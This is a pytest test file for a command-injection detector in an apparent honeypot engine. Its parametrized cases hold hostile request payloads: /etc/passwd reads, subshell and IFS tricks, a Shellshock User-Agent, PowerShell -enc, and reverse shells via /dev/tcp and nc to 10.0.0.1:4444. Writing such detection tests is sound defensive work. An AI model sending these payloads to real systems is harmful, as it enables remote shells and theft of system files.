from __future__ import annotations

import pytest

from engine.collectors.request_collector import RequestCollector
from engine.core.detection import AttackCategory, Severity
from engine.detectors.command_injection import CommandInjectionDetector
from engine.server.response_simulator import simulate_response


def _ctx(
    target: str = "/",
    *,
    method: str = "GET",
    headers: dict[str, str] | None = None,
    body: str = "",
):
    return RequestCollector().collect(
        "198.51.100.10",
        method,
        target,
        headers or {"Host": "localhost"},
        body,
    )


@pytest.mark.parametrize(
    "target,expected_rule",
    [
        ("/run?cmd=%3Bid%3Bcat+/etc/passwd", "operator_and_command"),
        ("/ping?host=127.0.0.1%7Cwhoami", "operator_and_command"),
        ("/ping?host='|id", "operator_and_command"),
        ("/ping?host=127.0.0.1%20%26%26%20uname%20-a", "operator_and_command"),
        ("/ping?host=127.0.0.1%0awhoami", "newline_command_injection"),
        ("/ping?host=127.0.0.1%0d%0aid", "newline_command_injection"),
        ("/run?cmd=$(whoami)", "subshell_execution"),
        ("/run?cmd=`id`", "subshell_execution"),
        ("/run?cmd=cat${IFS}/etc/passwd", "ifs_bypass"),
        ("/run?cmd=;id$IFS", "ifs_bypass"),
        ("/run?cmd=;%20/bin/bash%20-c%20id", "binary_path_execution"),
        ("/run?cmd=%26+cmd.exe+/c+whoami", "windows_command_injection"),
        ("/run?cmd=%7C+powershell+-enc+AAAA", "windows_command_injection"),
        ("/run?cmd=;bash+-i+>%26+/dev/tcp/10.0.0.1/4444+0>%261", "reverse_shell"),
        ("/run?cmd=;nc+-e+/bin/sh+10.0.0.1+4444", "reverse_shell"),
        ("/run?cmd=;mkfifo+/tmp/f;cat+/tmp/f", "reverse_shell"),
    ],
)
def test_command_injection_payloads_detected(target: str, expected_rule: str):
    detector = CommandInjectionDetector()
    results = detector.analyze(_ctx(target))
    assert results, f"Expected detection for {target}"
    assert all(r.category == AttackCategory.COMMAND_INJECTION for r in results)
    assert any(expected_rule in r.reason for r in results), (
        f"Expected rule {expected_rule!r} in {[r.reason for r in results]}"
    )


def test_shellshock_header_detected_as_critical():
    detector = CommandInjectionDetector()
    ctx = _ctx(
        "/cgi-bin/status",
        headers={
            "Host": "localhost",
            "User-Agent": '() { :; }; /bin/bash -c "id"',
        },
    )
    results = detector.analyze(ctx)
    assert results
    assert any(r.severity == Severity.CRITICAL and "shellshock" in r.reason for r in results)


def test_command_injection_in_post_body():
    detector = CommandInjectionDetector()
    ctx = _ctx(
        "/ping",
        method="POST",
        headers={"Host": "localhost", "Content-Type": "application/x-www-form-urlencoded"},
        body="host=127.0.0.1%0acat%20/etc/passwd",
    )
    results = detector.analyze(ctx)
    assert results
    assert any("newline_command_injection" in r.reason for r in results)


@pytest.mark.parametrize(
    "target,headers",
    [
        ("/", {"Host": "localhost", "User-Agent": "Mozilla/5.0 (X11; Linux x86_64)"}),
        ("/search?q=cat+and+dog", {"Host": "localhost", "User-Agent": "curl/8.0.1"}),
        ("/blog/bash-scripting-101", {"Host": "localhost"}),
        ("/api/items?a=1;id=42", {"Host": "localhost", "User-Agent": "SDK/1.0 (Linux; id=42)"}),
        ("/api/users?sort=id&cmd=view", {"Host": "localhost"}),
    ],
)
def test_legitimate_requests_do_not_trigger_command_injection(
    target: str, headers: dict[str, str]
):
    detector = CommandInjectionDetector()
    assert detector.analyze(_ctx(target, headers=headers)) == []


def test_response_simulator_static_decoy_for_command_endpoints():
    get_resp = simulate_response("/ping?host=;id", "GET")
    assert b"200 OK" in get_resp
    assert b";id" not in get_resp

    post_resp = simulate_response("/run", "POST")
    assert b"400 Bad Request" in post_resp

    head_resp = simulate_response("/ping", "HEAD")
    assert b"200 OK" in head_resp
    assert head_resp.endswith(b"\r\n\r\n")
